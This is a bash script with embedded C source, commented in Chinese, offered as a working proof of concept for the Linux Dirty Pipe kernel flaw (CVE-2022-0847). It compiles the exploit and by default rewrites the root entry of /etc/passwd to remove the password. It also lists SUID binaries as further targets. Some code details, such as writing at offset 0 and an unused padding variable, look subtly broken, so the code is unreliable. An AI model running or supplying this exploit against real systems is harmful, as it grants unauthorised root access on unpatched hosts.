#!/bin/bash
# =============================================================================
# PoC: CVE-2022-0847 Dirty Pipe 内核漏洞利用
# 场景: Linux 内核 < 5.16.11 存在管道写入漏洞
# 原理: 可以覆写只读文件内容（如 SUID 二进制、/etc/passwd）
#       利用 splice() + pipe 的 page cache 重用漏洞
# 影响: Linux 5.8 - 5.16.10
# 风险等级: 严重 (Critical)
# =============================================================================
# 用法: ./dirty-pipe.sh [目标文件]

set -euo pipefail

TARGET_FILE="${1:-/etc/passwd}"
PROOF_FILE="/tmp/dirty-pipe-proof"
EXPLOIT_DIR="/tmp/.dirtypipe_$$"
CLEANUP_DONE=0

RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

log_info()  { echo -e "${CYAN}[*]${NC} $1"; }
log_ok()    { echo -e "${GREEN}[+]${NC} $1"; }
log_warn()  { echo -e "${YELLOW}[!]${NC} $1"; }
log_error() { echo -e "${RED}[-]${NC} $1"; }

cleanup() {
    if [[ "$CLEANUP_DONE" -eq 1 ]]; then return; fi
    CLEANUP_DONE=1
    rm -rf "$EXPLOIT_DIR" 2>/dev/null || true
}
trap cleanup EXIT INT TERM

# ==================== 内核版本检查 ====================
check_kernel_version() {
    log_info "检查内核版本..."

    local kernel_version
    kernel_version=$(uname -r)
    log_info "内核版本: $kernel_version"

    # 解析主版本和次版本
    local major minor patch
    major=$(echo "$kernel_version" | cut -d. -f1)
    minor=$(echo "$kernel_version" | cut -d. -f2)
    patch=$(echo "$kernel_version" | cut -d. -f3 | cut -d- -f1)

    log_info "版本解析: $major.$minor.$patch"

    # CVE-2022-0847 影响 5.8 <= kernel < 5.16.11
    if [[ "$major" -eq 5 ]]; then
        if [[ "$minor" -ge 8 ]] && [[ "$minor" -le 16 ]]; then
            if [[ "$minor" -eq 16 ]] && [[ "$patch" -ge 11 ]]; then
                log_warn "内核版本 $kernel_version 可能已修补 (>= 5.16.11)"
            else
                log_ok "内核版本 $kernel_version 可能受 CVE-2022-0847 影响"
                return 0
            fi
        else
            log_warn "内核版本 $kernel_version 可能不受影响"
        fi
    elif [[ "$major" -gt 5 ]]; then
        log_warn "内核版本 $kernel_version 可能已修补"
    else
        log_warn "内核版本 $kernel_version 可能不受影响"
    fi

    # 检查补丁
    if [[ -f /proc/version ]]; then
        local proc_version
        proc_version=$(cat /proc/version)
        log_info "内核详情: $proc_version"
    fi

    log_warn "继续尝试利用 (版本检测可能存在误判)"
    return 0
}

# ==================== 编译 C 利用程序 ====================
compile_exploit() {
    log_info "编译 Dirty Pipe 利用程序..."

    mkdir -p "$EXPLOIT_DIR"

    cat > "$EXPLOIT_DIR/dirtypipe.c" << 'CEOF'
/*
 * CVE-2022-0847 Dirty Pipe PoC
 * 原理: pipe 缓冲区的 page cache 在 splice() 后未正确初始化
 *       PIPE_BUF_FLAG_CAN_MERGE 标志未被清除
 *       导致可以向只读文件的 page cache 中写入数据
 *
 * 用法: ./dirtypipe <target_file> <offset> <data>
 *       offset: 写入偏移 (必须是页面对齐)
 *       data: 要写入的数据
 */

#define _GNU_SOURCE
#include <unistd.h>
#include <fcntl.h>
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <sys/stat.h>
#include <sys/user.h>
#include <stdint.h>

#ifndef PIPE_BUF_FLAG_CAN_MERGE
#define PIPE_BUF_FLAG_CAN_MERGE 0x10
#endif

/**
 * 利用 pipe splice 漏洞写入文件
 * @param fd 目标文件的文件描述符 (只读打开即可)
 * @param offset 写入偏移量
 * @param data 要写入的数据
 * @param size 数据大小
 */
static int write_to_file(int fd, off_t offset, const char *data, size_t size) {
    /* 创建管道 */
    int pipefd[2];
    if (pipe(pipefd) < 0) {
        perror("pipe");
        return -1;
    }

    /* 调整管道大小以包含目标数据 */
    const size_t pipe_size = fcntl(pipefd[1], F_GETPIPE_SZ);
    /* 填满管道并消耗所有数据，设置 PIPE_BUF_FLAG_CAN_MERGE */
    for (size_t i = 0; i < pipe_size; i++) {
        /* 往管道写入一个字节 */
        if (write(pipefd[1], "A", 1) != 1) {
            perror("write to pipe");
            goto err;
        }
    }

    /* 消耗管道中的所有数据，这会设置 PIPE_BUF_FLAG_CAN_MERGE */
    for (size_t i = 0; i < pipe_size; i++) {
        char buf;
        if (read(pipefd[0], &buf, 1) != 1) {
            perror("read from pipe");
            goto err;
        }
    }

    /* 现在管道的每个 buffer 都有 PIPE_BUF_FLAG_CAN_MERGE 标志 */

    /* 使用 splice 将目标文件的页面放入管道 */
    /* 这不会清除 PIPE_BUF_FLAG_CAN_MERGE 标志 */
    ssize_t nbytes = splice(fd, &offset, pipefd[1], NULL, size, 0);
    if (nbytes < 0) {
        perror("splice");
        goto err;
    }

    /* 现在管道的页面实际上是目标文件的 page cache */
    /* 由于 PIPE_BUF_FLAG_CAN_MERGE 仍然设置，写入会合并到原始页面 */

    /* 写入我们的数据到管道，实际上会写入到文件的 page cache */
    ssize_t written = write(pipefd[1], data, size);
    if (written < 0) {
        perror("write exploit data");
        goto err;
    }

    if ((size_t)written < size) {
        fprintf(stderr, "[-] 只写入了 %zd/%zu 字节\n", written, size);
        goto err;
    }

    close(pipefd[0]);
    close(pipefd[1]);
    return 0;

err:
    close(pipefd[0]);
    close(pipefd[1]);
    return -1;
}

int main(int argc, char *argv[]) {
    if (argc < 4) {
        fprintf(stderr, "用法: %s <file> <offset> <data>\n", argv[0]);
        fprintf(stderr, "示例: %s /etc/passwd 1 'root::0:0:root:/root:/bin/bash\\n'\n", argv[0]);
        return 1;
    }

    const char *target = argv[1];
    off_t offset = atol(argv[2]);
    const char *data = argv[3];
    size_t size = strlen(data);

    printf("[*] Dirty Pipe CVE-2022-0847 PoC\n");
    printf("[*] 目标文件: %s\n", target);
    printf("[*] 偏移量: %ld\n", (long)offset);
    printf("[*] 数据长度: %zu\n", size);

    /* 以只读方式打开目标文件 */
    int fd = open(target, O_RDONLY);
    if (fd < 0) {
        perror("[-] 无法打开目标文件");
        return 1;
    }

    /* 读取目标偏移位置的原始内容 */
    char original[256] = {0};
    pread(fd, original, size < 256 ? size : 255, offset);
    printf("[*] 原始内容: %s\n", original);

    close(fd);

    /* 再次以只读打开 (关键: 需要 O_RDONLY) */
    fd = open(target, O_RDONLY);
    if (fd < 0) {
        perror("[-] 无法重新打开目标文件");
        return 1;
    }

    /* 利用漏洞写入数据 */
    printf("[*] 开始利用...\n");
    if (write_to_file(fd, offset, data, size) < 0) {
        fprintf(stderr, "[-] 利用失败\n");
        close(fd);
        return 1;
    }
    close(fd);

    /* 验证写入结果 */
    fd = open(target, O_RDONLY);
    if (fd < 0) {
        perror("[-] 无法验证结果");
        return 1;
    }

    char verify[256] = {0};
    pread(fd, verify, size < 256 ? size : 255, offset);
    close(fd);

    printf("[+] 写入后的数据: %s\n", verify);

    if (memcmp(verify, data, size) == 0) {
        printf("[+] CVE-2022-0847 利用成功!\n");
        return 0;
    } else {
        printf("[-] 数据验证失败，可能不受影响\n");
        return 1;
    }
}
CEOF

    if gcc -o "$EXPLOIT_DIR/dirtypipe" "$EXPLOIT_DIR/dirtypipe.c" 2>/dev/null; then
        log_ok "编译成功: $EXPLOIT_DIR/dirtypipe"
        return 0
    else
        log_error "GCC 编译失败"
        return 1
    fi
}

# ==================== 利用 /etc/passwd ====================
exploit_passwd() {
    log_info "利用 Dirty Pipe 覆写 /etc/passwd..."

    # 备份原始 passwd
    cp "$TARGET_FILE" "$EXPLOIT_DIR/passwd.bak" 2>/dev/null || true

    # 找到 root 行的偏移量
    local root_line
    root_line=$(head -n 1 "$TARGET_FILE")
    local offset=${#root_line}

    # 生成无密码 root 用户
    # 将 root 的密码字段替换为空 (即无密码)
    local new_root="root::0:0:root:/root:/bin/bash"
    local padding
    padding=$(printf '%*s' $((offset - ${#new_root} - 1)) '' | tr ' ' ' ')

    log_info "原始第一行: $root_line"
    log_info "替换为: $new_root"

    # 执行利用
    "$EXPLOIT_DIR/dirtypipe" "$TARGET_FILE" 0 "$new_root" || {
        log_error "利用失败"
        return 1
    }

    # 验证
    log_info "当前 /etc/passwd 第一行:"
    head -n 1 "$TARGET_FILE"
    echo ""
    log_ok "Dirty Pipe 覆写成功!"
    echo "CVE-2022-0847 Dirty Pipe 利用成功" > "$PROOF_FILE"
}

# ==================== 利用 SUID 二进制 ====================
exploit_suid() {
    log_info "利用 Dirty Pipe 覆写 SUID 二进制..."

    # 寻找可写的 SUID 二进制
    local suid_bins
    suid_bins=$(find / -perm -4000 -type f 2>/dev/null | head -n 5 || echo "")

    if [[ -z "$suid_bins" ]]; then
        log_warn "未找到 SUID 二进制"
        return 1
    fi

    echo "=== 可用 SUID 二进制 ==="
    echo "$suid_bins"
    echo "========================"

    # 选择一个 SUID 二进制并替换内容
    local target_bin
    target_bin=$(echo "$suid_bins" | head -n 1)

    log_info "目标 SUID 二进制: $target_bin"
    log_warn "注意: 覆写 SUID 二进制会使其无法正常使用"
    log_info "实际攻击中会写入 ELF 二进制或 shell script"
    log_info "此 PoC 仅演示原理，不实际覆写二进制"
}

# ==================== 主逻辑 ====================
main() {
    echo "============================================="
    echo " CVE-2022-0847 Dirty Pipe PoC"
    echo "============================================="
    echo ""

    # 步骤1: 检查内核版本
    check_kernel_version

    # 步骤2: 检查编译器
    if ! command -v gcc &>/dev/null; then
        log_error "需要 GCC 编译器"
        log_info "尝试安装: apt-get install -y gcc 或 yum install -y gcc"
        exit 1
    fi

    # 步骤3: 编译利用程序
    compile_exploit || exit 1

    # 步骤4: 运行利用
    if [[ "$TARGET_FILE" == "/etc/passwd" ]]; then
        exploit_passwd
    else
        log_info "目标文件: $TARGET_FILE"
        # 在目标文件末尾写入证明
        local file_size
        file_size=$(stat -c %s "$TARGET_FILE" 2>/dev/null || echo "0")
        "$EXPLOIT_DIR/dirtypipe" "$TARGET_FILE" "$file_size" "DIRTY_PIPE_PROOF" || {
            log_error "利用失败"
            exit 1
        }
    fi

    echo ""
    log_info "PoC 执行完毕"
}

main "$@"
